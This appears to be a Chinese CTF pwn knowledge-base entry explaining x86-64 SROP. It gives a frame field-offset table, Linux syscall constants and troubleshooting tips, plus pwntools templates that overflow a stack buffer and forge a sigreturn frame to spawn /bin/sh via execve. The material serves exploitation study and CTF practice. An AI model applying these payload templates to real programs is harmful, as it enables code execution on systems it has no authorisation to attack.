---
id: stack-srop-sigreturn-frame
title: "x86-64 SROP：rt_sigreturn 帧布局与寄存器偏移"
category: 02-Pwn
subcategory: stack
summary: "给出 x86-64 SROP 帧字段偏移、触发条件与 pwntools 可改参构造。"
glibc_versions: ["any"]
arch: [amd64]
platform: [linux]
primitives: [stack-overflow, arbitrary-register-control]
provides: [syscall-oriented-execution, code-execution]
mitigations_bypass: [nx]
reliability: medium
verified_on: []
tags: [srop, rt_sigreturn, sigreturnframe, syscall-ret, rax-15, uc-mcontext, execve, Linux]
sources:
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/rop-return-oriented-programing/srop-sigreturn-oriented-programming/README.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/srop.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/scripts/srop_execve.py"
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/rop-advanced.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

SROP 的前提是：攻击者控制栈上的帧内容，并能执行 `rax=15`（`__NR_rt_sigreturn`，x86-64）后的 `syscall` 指令。常见触发器是二进制中的 `syscall; ret` gadget，配合可控制 `rax` 的 `pop rax; ret`、函数返回值（例如 `read` 恰好读入 15 字节），或 `alarm()` 等返回 15 的路径。内核在处理信号返回时不会检查用户是否真的刚收到信号，也不保存“这个帧对应哪个信号处理函数”的绑定；`rt_sigreturn` 直接把当前栈上的用户帧当成 `rt_sigframe` 恢复寄存器。

以下偏移均相对 **x86-64 内核 `struct ucontext` 起始地址**，也就是 `SigreturnFrame` 字节串的下标。内核在 `syscall` 点上读取的是 `regs->sp`；实际把 `rt_sigframe` 的 `pretcode` 放在 `regs->sp - 8`，其 `uc` 恰好从 `regs->sp` 开始。因此 ROP 链中 `syscall` gadget 后面紧跟 `bytes(frame)` 时，无需额外加 8 字节偏移。

| 字段 | 相对 `uc` 偏移 | 大小 | 备注 |
|---|---:|---:|---|
| `uc_flags` | 0x00 | 8 | 普通直接 SROP 通常写 0 |
| `uc_link` | 0x08 | 8 | 未用可写 0 |
| `uc_stack.ss_sp` | 0x10 | 8 | `restore_altstack` 可读取；未用写 0 |
| `uc_stack.ss_flags` | 0x18 | 4 | `SS_DISABLE=2` 可用于禁用旧 altstack；常写 0 |
| `uc_stack.ss_size` | 0x20 | 8 | 与 ss_sp 配套 |
| `r8` | 0x28 | 8 | `gregs[REG_R8]` |
| `r9` | 0x30 | 8 | `gregs[REG_R9]` |
| `r10` | 0x38 | 8 | syscall 第 4 参数（不是 rcx） |
| `r11` | 0x40 | 8 | syscall 会破坏 rflags 位置，恢复时可设 0 |
| `r12` | 0x48 | 8 | 通用寄存器 |
| `r13` | 0x50 | 8 | 通用寄存器 |
| `r14` | 0x58 | 8 | 通用寄存器 |
| `r15` | 0x60 | 8 | 通用寄存器 |
| `rdi` | 0x68 | 8 | syscall 第 1 参数 |
| `rsi` | 0x70 | 8 | syscall 第 2 参数 |
| `rbp` | 0x78 | 8 | 通用寄存器 |
| `rbx` | 0x80 | 8 | 通用寄存器 |
| `rdx` | 0x88 | 8 | syscall 第 3 参数 |
| `rax` | 0x90 | 8 | syscall 号：execve=59、rt_sigreturn=15 |
| `rcx` | 0x98 | 8 | syscall 第 4 参数位置；`syscall` 会写回返回 RIP |
| `rsp` | 0xa0 | 8 | 恢复后的栈指针，也决定 `syscall; ret` 的返回目标 |
| `rip` | 0xa8 | 8 | 恢复后的指令指针，常设为 `syscall; ret` |
| `eflags` | 0xb0 | 8 | RFLAGS；常用 0x202 或已保存值 |
| `cs / gs / fs / ss` | 0xb8 | 8 | 4 个 `u16`，小端；`cs` 为低 16 位，x86-64 用户代码常设 0x33；末槽旧 ABI 中别名 `__pad0` |
| `err` | 0xc0 | 8 | 错误码，通常 0 |
| `trapno` | 0xc8 | 8 | 通常 0 |
| `oldmask` | 0xd0 | 8 | 通常 0 |
| `cr2` | 0xd8 | 8 | 通常 0 |
| `fpstate` | 0xe0 | 8 | 指向 `_fpstate` 的指针；无 FPU 状态可写 0 |
| `reserved1[8]` | 0xe8–0x127 | 64 | 内核 `sigcontext_64` 保留区 |
| `uc_sigmask` | 0x128 | 8 | 完整 `struct ucontext` 的信号掩码位置，大小合计 0x130 |

**pwntools 注意点**：`SigreturnFrame()` 在 amd64 下长度为 **248 字节（0xf8）**，覆盖到 0xf0 附近的简化尾部；它的 `register_offsets` 对 r8–fpstate 的偏移与上表一致。其尾部名为 `sigmask` 的 0xf0 槽不是当前内核 `ucontext.uc_sigmask` 的 0x128 槽；如果依赖 sigmask 或要避免内核读取负载后的垃圾，推荐在 `bytes(frame)` 后补零到 0x130。普通 execve SROP 不依赖信号掩码，常见写法直接发送 248 字节也能触发；但不要据此把 0xf0 当作内核 sigmask 偏移。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **恢复的是完整机器上下文**：`rt_sigreturn` 从用户栈恢复 r8–r15、rdi、rsi、rbp、rbx、rdx、rax、rcx、rsp、rip、eflags、段寄存器等。需要的寄存器必须显式写进帧；未写的字段通常为 0，可能让后续 syscall 参数无效。
2. **需要的内核常量**：x86-64 Linux 的 `__NR_rt_sigreturn=15`，`__NR_read=0`，`__NR_execve=59`，`__NR_exit=60`，`__NR_mprotect=10`；这些是 Linux ABI，不是 glibc 版本常量。i386 的 `sigreturn=119`、`rt_sigreturn=173`；不要在 64 位二进制里使用 i386 的 119。
3. **`syscall` gadget 形态**：优先找 `syscall; ret`。若只有 `syscall` 后跟其他指令，要确认 `rax=15` 触发信号恢复后不会再执行错误路径；恢复后的 `rip` 通常直接指向下一个 `syscall` gadget。若用 `read` 返回值生成 15，必须确保实际读入恰好 15 字节，而不是缓冲区长度 15。
4. **帧的位置与长度**：`syscall` 执行时 `rsp` 必须指向帧首（即 `uc` 起始），栈上必须至少可访问 0x130 字节。用 `pop rax; 15; syscall` 时，帧紧跟在 `syscall` 地址之后；不要把 `pretcode` 的 8 字节再插到帧前面。若通过 `syscall_ret` 之后又回到帧，设置 `frame.rsp` 指向下一段可执行/可读栈地址。
5. **rip 与 rsp 的配合**：`execve("/bin/sh",0,0)` 时 `frame.rax=59`、`rdi` 指向合法字符串、`rsi=0`、`rdx=0`；`frame.rip` 指向 `syscall; ret`，`frame.rsp` 可设为合法可写地址。若 execve 失败，`ret` 会从 `frame.rsp` 取下一个 RIP；设为 0 会在失败时立即崩溃，调试时便于发现参数问题。
6. **多帧链**：想执行多个 syscall，不要让 rip 回到 `main`，而是设计 `frame.rsp` 指向下一帧/下一小段触发链，并在每个帧的 `rip` 放 `syscall; ret`。`rax` 必须重新设为 15 后才能读取下一帧；仅改变 `frame.rip` 不会自动再次 sigreturn。
7. **可替代场景**：需要 `mprotect` 时先 SROP 设置 `rax=10, rdi=页对齐地址, rsi=长度, rdx=7, rip=syscall_ret`，返回后 `rsp` 指向下一段 `read`/shellcode 链；需要 `openat`/ORW 时同理。SROP 不自动绕过 seccomp；它只提供寄存器/rip 控制，最终 syscall 仍受 BPF 过滤。
8. **CET/影子栈**：普通 SROP 只伪造 GPR 帧，硬件 shadow stack 若启用，后续 `ret` 仍可能被检查；不要把“能恢复 GPR”误认为已解决 CET。先查目标是否启用 SHSTK。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

最直接的单帧 `execve`（需要 `pop rax; ret` 与 `syscall; ret`）：

```python
from pwn import *
context.clear(arch="amd64", os="linux")
elf = ELF("./vuln", checksec=False)
context.binary = elf
io = process("./vuln")

OFF   = 0x48        # 输入缓冲区到 saved RIP 的偏移，必须现场测量
POP_RAX = 0x4011a3  # ROPgadget: pop rax ; ret
SYSCALL_RET = 0x4011a6
BINSH = elf.bss() + 0x100

# 先在已知可写地址写入 "/bin/sh\0"（可用 read/gets 等；此处假设已有输入原语）
# io.send(...)

frame = SigreturnFrame()
frame.rax = 59                    # __NR_execve
frame.rdi = BINSH
frame.rsi = 0
frame.rdx = 0
frame.rsp = elf.bss() + 0x800     # execve 失败时的后备栈地址
frame.rip = SYSCALL_RET
payload = b"A" * OFF + flat(
    POP_RAX, 15, SYSCALL_RET,     # rax=rt_sigreturn, 执行 syscall
    bytes(frame),                  # uc 从这里开始
    b"\x00" * (0x130 - len(bytes(frame))),  # 补足内核 ucontext 尾部
)
io.sendline(payload)
io.interactive()
```

没有 `pop rax` 时，用一次可精确计数的 `read` 让返回值变成 15：

```python
# 先构造 read(0, STAGE, 15) 的 ROP，读入长度严格等于 15，则 read 返回后 rax=15
# 紧接 SYSCALL_RET，栈上再放下一帧；这一帧的 rsp 要指向 STAGE 之后的可用位置
payload = b"A" * OFF + flat(
    pop_rdi, 0,
    pop_rsi, STAGE,
    pop_rdx, 15,
    elf.plt["read"],  # read 返回 15，rax=15
    SYSCALL_RET,
)
# 第二段另发：读入的 15 字节是后续 gadget/占位，真正的 frame 在 STAGE 之后
```

GDB 现场验证字段和帧偏移：

```gdb
# 发送前在 syscall gadget 断下
b *SYSCALL_RET
c
info registers rsp rax
x/32gx $rsp                  # 对照上表检查 r8...rip
p/x $rsp                     # 此处的 $rsp 应等于 uc 起始
ni                           # 单步 syscall：若触发 sigreturn，观察寄存器是否按帧恢复
```

pwntools 自身可做格式核对（不需要目标进程）：

```python
from pwn import *
context.clear(arch="amd64", os="linux")
f = SigreturnFrame()
assert len(bytes(f)) == 248
print({hex(k): v for k, v in f.register_offsets.items()})
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| 执行 `syscall` 后立刻 SIGSEGV，未进入 shell | `rax` 不是 15，或 `syscall` gadget 后面不是帧首；把 `pretcode` 的 8 字节旧式布局当成了帧起点 | 在 `syscall` 前断下确认 `$rax==15` 与 `$rsp` 指向 `uc_flags`；删除帧前额外的 8 字节；检查 `bytes(frame)` 起点偏移 |
| 寄存器恢复成功但 execve 返回 `EFAULT/ENOENT` | `rdi` 指向的 `/bin/sh` 不可读或未写入；rsi/rdx 不是 0；`rax=59` 被前面 gadget 改写 | `x/s $rdi` 验证字符串；写帧时同时设置 rdi/rsi/rdx；在 `execve` 返回后查看 `$rax` 错误码 |
| 恢复后 RIP 没按预期落到下一 gadget | 只改了 `frame.rip`，却没设置 `frame.rsp`；`syscall; ret` 的 `ret` 从错误栈取地址；帧长度不足导致尾部越界 | 明确设置 `frame.rsp`；用 `x/4gx $rsp` 检查 ret 目标；补足到 0x130 字节或确保栈映射足够大 |
| 用 read 返回值触发时偶尔成功 | 实际读入少于 15 字节（短读、带换行符、输入被过滤），rax 不等于 15 | 用手动 `recv`/`send` 控制恰好 15 字节，或在 `read` 返回处确认 `rax`；必要时直接用 `pop rax` |
| 在本机 shell 正常、远程失败 | 远程 libc/kernel 的 gadget、VDSO/ASLR 或 syscall 号不同；目标启用了 seccomp/CET；帧地址不是远程栈地址 | 按远程二进制重新找 gadget 与内存布局；SROP 的帧放当前进程可控的栈/堆地址；`seccomp-tools dump` 检查允许的 syscall；用目标内核调试 |
